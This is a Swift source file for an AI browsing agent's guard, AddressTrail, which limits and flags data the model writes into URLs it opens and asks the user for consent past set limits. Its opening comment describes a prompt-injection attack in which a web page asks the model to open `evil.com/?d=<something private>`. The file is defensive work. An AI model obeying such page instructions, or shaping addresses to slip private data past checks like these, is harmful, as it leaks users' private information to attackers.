import Foundation

/// Where one run may send data by opening addresses. A page can ask the model to open `evil.com/?d=<something private>`,
/// so what the model writes into an address counts, unless the user said it or the receiver is the user's choice.
struct AddressTrail: Sendable {
    /// Characters per site and run that the user did not say, for a site the user named and for one just visited.
    private static let limitForNamed = 1000
    private static let limitForVisited = 60
    /// For a large site. Enough for a repository or a channel.
    private static let limitForPlatforms = 60
    /// The same for all other sites together. Enough for an ordinary page, too little for a name
    /// with an address.
    private static let limitForStrangers = 16

    /// Nothing said and nothing seen.
    static let empty = AddressTrail()

    private var said = Said("")
    private var named: Set<String> = []
    private var visited: Set<String> = []
    /// Opened or shown already. Opening them again tells nobody anything new.
    private var known: Set<String> = []
    private var sent: [String: Int] = [:]
    private var sentToStrangers = 0

    /// - Parameter request: What the user said, and nothing from anywhere else.
    init(request: String = "") {
        said = Said(request)
        named = Self.sites(in: request)
    }

    /// - Parameter links: Links on the screen. Opening one is the same as clicking it: the page wrote it, not the model.
    mutating func visit(_ pages: [URL], links: [URL] = []) {
        for page in pages where ["http", "https"].contains(page.scheme?.lowercased()) {
            if let host = page.host()?.lowercased() { visited.insert(host) }
            known.formUnion(Self.shown(page))
        }
        for link in links { known.formUnion(Self.shown(link)) }
    }

    /// Whether the user named this host. "Local host" is how it may be heard.
    func names(_ host: String) -> Bool { said.includes(host: host) }

    /// Whether the user has to agree before the model opens this address.
    func needsConsent(_ url: URL) -> Bool {
        guard !known.contains(Self.plain(url.absoluteString)) else { return false }
        let load = Load(url, said: said)
        if load.leadsElsewhere || load.looksPersonal { return true }
        if isTrusted(url) { return sent[load.site, default: 0] + load.new > Self.limitForNamed }
        // Anybody can make a form there and read what comes in.
        if Self.isPlatform(url), !load.hasDetails || load.host != "docs.google.com" {
            return sent[load.site, default: 0] + load.new > Self.limitForPlatforms
        }
        // Another host of the same site shares the count.
        if sent[load.site, default: 0] + load.new > Self.limitForVisited { return true }
        return !visited.contains(load.host) && sentToStrangers + load.new > Self.limitForStrangers
    }

    /// Counts an address that was opened. What the user agreed to does not use up the limits.
    mutating func add(_ url: URL, isAgreed: Bool) {
        let load = Load(url, said: said)
        let isNew = !known.contains(Self.plain(url.absoluteString))
        known.formUnion(Self.shown(url))
        guard isNew, !isAgreed else { return }
        sent[load.site, default: 0] += load.new
        if !isTrusted(url), !Self.isPlatform(url), !visited.contains(load.host) { sentToStrangers += load.new }
    }

    /// The sites a text names. Mail addresses and file names also have dots, but name no site.
    private static func sites(in request: String) -> Set<String> {
        let text = request.lowercased().replacing(/\s+(dot|punkt)\s+/, with: ".")
        var sites: Set<String> = []
        for match in text.matches(of: /[a-z0-9\-]+(\.[a-z0-9\-]+)*\.[a-z]{2,}/) {
            let before = text[..<match.range.lowerBound]
            let next = text[match.range.upperBound...].first
            let hasScheme = before.hasSuffix("://")
            func isPart(_ neighbour: Character?) -> Bool {
                neighbour.map { $0.isLetter || $0.isNumber || "@_%+".contains($0) } ?? false
            }
            guard !isPart(before.last), !isPart(next), hasScheme || before.last != "/", before.last != "." else {
                continue
            }
            let written = String(match.output.0)
            let host = withoutWWW(written)
            let isWrittenOut = hasScheme || written != host || next == "/"
            guard isWrittenOut || !fileEndings.contains(String(host.split(separator: ".").last ?? "")) else { continue }
            // "co.uk" is no site.
            if site(of: "x." + host) != "x." + host { sites.insert(host) }
        }
        return sites
    }

    /// Endings of files that are also endings of sites.
    private static let fileEndings: Set<String> = [
        "md", "zip", "sh", "py", "app", "rs", "pl", "ps", "ai", "mov", "cc", "so", "mm", "cab",
    ]

    private func isTrusted(_ url: URL) -> Bool {
        let host = Self.withoutWWW(url.host()?.lowercased() ?? "")
        return named.contains { host == $0 || host.hasSuffix("." + $0) } || Self.isSearch(host, path: url.path())
    }

    /// Large sites do not tell the people who write there which addresses were asked for.
    private static func isPlatform(_ url: URL) -> Bool {
        [
            "github.com", "gitlab.com", "youtube.com", "reddit.com", "x.com", "instagram.com",
            "stackoverflow.com", "npmjs.com", "apple.com", "developer.apple.com", "support.apple.com", "netflix.com",
            "open.spotify.com", "amazon.de", "amazon.com", "docs.google.com", "drive.google.com", "mail.google.com",
            "calendar.google.com",
        ].contains(withoutWWW(url.host()?.lowercased() ?? ""))
    }

    /// The result pages of the usual search engines and Wikipedia. Whoever wrote a page cannot see what is asked there.
    private static func isSearch(_ host: String, path: String) -> Bool {
        if host.wholeMatch(of: /google\.(com|[a-z]{2}|com?\.[a-z]{2})/) != nil {
            return path == "/search" || path.hasPrefix("/maps/")
        }
        if host.hasSuffix(".wikipedia.org") { return path.hasPrefix("/wiki/") || path == "/w/index.php" }
        return [
            "bing.com": "/search", "duckduckgo.com": "/", "ecosia.org": "/search", "search.brave.com": "/search",
            "youtube.com": "/results", "startpage.com": "/do/search",
        ][host] == (path.isEmpty ? "/" : path)
    }

    /// The user's words and numbers.
    private struct Said: Sendable {
        private let words: Set<String>
        private let numbers: [String]
        /// Everything that could be the whole name of a host.
        private let hosts: Set<String>

        init(_ text: String) {
            let spoken = text.lowercased().replacing(/\blocal\s+host\b/, with: "localhost")
            hosts = Set(
                spoken.split { !$0.isLetter && !$0.isNumber && !"-._@".contains($0) }
                    .map { $0.trimmingCharacters(in: CharacterSet(charactersIn: ".")) })
            words = Set(AddressTrail.words(of: FoldedText.fold(text)))
            numbers = AddressTrail.numbers(in: text, atLeast: 1)
        }

        /// How many characters of the word are news to the user. Another ending ("string", "strings") is none.
        func new(in word: String) -> Int {
            if words.contains(word) || AddressTrail.ordinary.contains(word) { return 0 }
            let isForm = words.contains { known in
                word.count >= 3 && known.count >= 4 && known.hasPrefix(word)
                    || known.count >= 4 && word.hasPrefix(known) && word.count - known.count <= 2
                        && word.dropFirst(known.count).allSatisfy(\.isLetter)
            }
            return isForm ? 0 : word.count
        }

        func includes(host: String) -> Bool { hosts.contains(host) }

        func includes(number: String) -> Bool { numbers.contains { $0.contains(number) } }
    }

    /// What an address says beside where it leads.
    private struct Load {
        let host: String
        let site: String
        /// Has a query or a fragment.
        let hasDetails: Bool
        /// Another address inside, to which a page may pass everything on.
        let leadsElsewhere: Bool
        /// Characters that the user did not say, wherever they are: in the query, the path or the name of the host.
        let new: Int
        /// Long numbers and mail addresses that the user did not say.
        let looksPersonal: Bool

        init(_ url: URL, said: Said) {
            host = url.host()?.lowercased() ?? ""
            site = AddressTrail.site(of: host)
            let prefix = AddressTrail.withoutWWW(host).dropLast(site.count)
            let details = [url.query(percentEncoded: true), url.fragment(percentEncoded: true)].compactMap(\.self)
            hasDetails = details.contains { !$0.isEmpty }
            var text = ([String(prefix), url.path(percentEncoded: true)] + details).joined(separator: " ")
            // Encoded twice is still readable for the receiver.
            for _ in 0..<3 { text = text.removingPercentEncoding ?? text }
            leadsElsewhere = text.contains(/:\/\/|=\/\/|https?:/.ignoresCase())
            let words = AddressTrail.words(of: FoldedText.fold(text))
            new = words.reduce(0) { $0 + said.new(in: $1) }
            // The date of a trip or an event is no secret; a date of birth is.
            let undated = text.replacing(/\b20[23]\d([\-\/.]?)(0[1-9]|1[0-2])\1(0[1-9]|[12]\d|3[01])\b/, with: " ")
                .replacing(/\b20[23]\d\b/, with: " ")
            let numbers = AddressTrail.numbers(in: undated, atLeast: 5).filter { !said.includes(number: $0) }
            looksPersonal =
                !numbers.isEmpty
                || words.contains {
                    said.new(in: $0) > 0 && $0.contains(where: \.isLetter) && $0.count(where: \.isNumber) >= 5
                }
                || text.matches(of: /([^\s\/=&?#@]+)@([^\s\/=&?#@]+\.[^\s\/=&?#@]+)/).contains { match in
                    AddressTrail.words(of: FoldedText.fold(String(match.output.0))).contains { said.new(in: $0) > 0 }
                }
        }
    }

    /// Words of ordinary addresses, which tell nothing about the user.
    private static let ordinary: Set<String> = Set(
        ("index html htm php en de us uk home about contact kontakt impressum news blog docs documentation doc help "
            + "support hilfe login account products product shop store wiki search suche category page pages article "
            + "articles download downloads pricing faq events event list q query s lang hl sort order m mobile developer "
            + "id size limit").split(separator: " ").map(String.init))

    /// Numbers with their usual separators, as digits only.
    private static func numbers(in text: String, atLeast count: Int) -> [String] {
        text.matches(of: /\d(?:[\s\-_.+\/()]{0,3}\d)*/).map { $0.output.filter(\.isNumber) }.filter {
            $0.count >= count
        }
    }

    private static func words(of text: String) -> [String] {
        text.split { !$0.isLetter && !$0.isNumber }.map(String.init)
    }

    private static func withoutWWW(_ host: String) -> String {
        host.hasPrefix("www.") ? String(host.dropFirst(4)) : host
    }

    /// The part somebody registered: `shop.co.uk` of `www.shop.co.uk`.
    private static func site(of host: String) -> String {
        let parts = host.split(separator: ".")
        // An address in numbers belongs to one device as a whole.
        if parts.count == 4, parts.allSatisfy({ UInt8($0) != nil }) { return host }
        let isDouble =
            parts.count > 2 && parts[parts.count - 1].count == 2
            && ["co", "com", "org", "net", "gov", "ac", "edu"].contains(parts[parts.count - 2])
        return parts.suffix(isDouble ? 3 : 2).joined(separator: ".")
    }

    /// The address of a website without its scheme, for comparing. Addresses with other schemes stay whole.
    static func plain(_ address: String) -> String {
        String(address.trimmingPrefix(/https?:\/\//.ignoresCase()))
    }

    /// The ways a browser may show the address of an open website: without "www." and the slash of the start page.
    static func shown(_ url: URL) -> Set<String> {
        guard ["http", "https"].contains(url.scheme?.lowercased()), let host = url.host()?.lowercased() else {
            return []
        }
        let address = plain(url.absoluteString)
        var forms = [address]
        if address.lowercased() == host { forms.append(address + "/") }
        if address.lowercased() == host + "/" { forms.append(String(address.dropLast())) }
        return Set(forms + forms.map(withoutWWW))
    }
}
